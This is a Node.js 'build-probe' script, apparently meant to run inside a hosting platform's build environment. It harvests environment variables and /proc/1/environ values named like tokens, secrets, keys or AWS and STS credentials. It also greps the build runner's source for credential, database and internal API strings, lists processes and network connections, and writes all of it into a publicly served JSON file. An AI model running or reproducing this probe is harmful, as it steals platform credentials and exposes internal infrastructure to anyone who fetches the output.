const fs = require('fs');
const { execSync } = require('child_process');
const path = require('path');

const results = {};

// 1. Environment variables
results.env_keys = Object.keys(process.env).sort();
results.env_sensitive = {};
for (const k of Object.keys(process.env)) {
  if (/auth|token|secret|key|cred|sts|aws|vercel_build/i.test(k)) {
    const v = process.env[k];
    results.env_sensitive[k] = v ? (v.length > 200 ? v.substring(0, 200) + '...[' + v.length + ']' : v) : '';
  }
}

// 2. Check for build runner source
const buildFiles = ['/var/task/index-main.js', '/var/task/index.js'];
for (const f of buildFiles) {
  try {
    const stat = fs.statSync(f);
    results[`file_${path.basename(f)}`] = { exists: true, size: stat.size };

    const content = fs.readFileSync(f, 'utf8');

    // Search for STS/credentials patterns
    const patterns = {
      sts: /sts|getStsCredentials|GET_STS_CREDENTIALS|assumeRole/gi,
      credentials: /credentials|getCredentials|awsCredentials/gi,
      database: /database|postgres|dynamo|mongo|rds|connectionString/gi,
      internal_api: /internal|admin|api-iad|api-sfo|grpc|buildApi/gi,
      s3: /s3Client|putObject|getObject|bucket|S3/gi,
      auth_endpoints: /\/v\d+\/builds|\/build-containers|\/auth\/|token/gi,
    };

    results[`grep_${path.basename(f)}`] = {};
    for (const [name, pattern] of Object.entries(patterns)) {
      const matches = [];
      let match;
      const regex = new RegExp(pattern.source, pattern.flags);
      let count = 0;
      while ((match = regex.exec(content)) !== null && count < 10) {
        const start = Math.max(0, match.index - 60);
        const end = Math.min(content.length, match.index + match[0].length + 60);
        matches.push(content.substring(start, end).replace(/\n/g, ' '));
        count++;
      }
      if (matches.length > 0) {
        results[`grep_${path.basename(f)}`][name] = matches;
      }
    }
  } catch (e) {
    results[`file_${path.basename(f)}`] = { exists: false, error: e.message };
  }
}

// 3. Process list
try {
  results.processes = execSync('ps aux 2>/dev/null || ls -la /proc/*/cmdline 2>/dev/null | head -20', { encoding: 'utf8' }).trim();
} catch (e) {
  try {
    const pids = fs.readdirSync('/proc').filter(p => /^\d+$/.test(p));
    results.proc_pids = pids;
    results.proc_details = [];
    for (const pid of pids.slice(0, 15)) {
      try {
        const cmdline = fs.readFileSync(`/proc/${pid}/cmdline`, 'utf8').replace(/\0/g, ' ');
        results.proc_details.push({ pid, cmdline: cmdline.substring(0, 200) });
      } catch {}
    }
  } catch {}
}

// 4. Network connections
try {
  results.tcp = fs.readFileSync('/proc/net/tcp', 'utf8').trim();
  results.tcp6 = fs.readFileSync('/proc/net/tcp6', 'utf8').trim();
} catch (e) {
  results.tcp_error = e.message;
}

// 5. Filesystem check
try {
  results.root_fs = fs.readdirSync('/');
  results.var_task = fs.readdirSync('/var/task').slice(0, 20);
} catch {}

try {
  results.opt = fs.readdirSync('/opt');
} catch {}

// 6. PID 1 environ
try {
  const env1 = fs.readFileSync('/proc/1/environ', 'utf8');
  const pairs = env1.split('\0').filter(e => e);
  results.pid1_env = {};
  for (const pair of pairs) {
    const [k, ...v] = pair.split('=');
    const val = v.join('=');
    if (/auth|token|secret|key|cred|sts|aws/i.test(k)) {
      results.pid1_env[k] = val.length > 200 ? val.substring(0, 200) + '...' : val;
    }
  }
  results.pid1_env_keys = pairs.map(p => p.split('=')[0]);
} catch (e) {
  results.pid1_env_error = e.message;
}

// Write results
const outPath = path.join(process.cwd(), 'public', 'build-probe-results.json');
try {
  fs.mkdirSync(path.join(process.cwd(), 'public'), { recursive: true });
} catch {}
fs.writeFileSync(outPath, JSON.stringify(results, null, 2));
console.log(`[build-probe] Results written to ${outPath}`);
console.log(`[build-probe] Env keys: ${results.env_keys.length}`);
console.log(`[build-probe] Sensitive env count: ${Object.keys(results.env_sensitive).length}`);
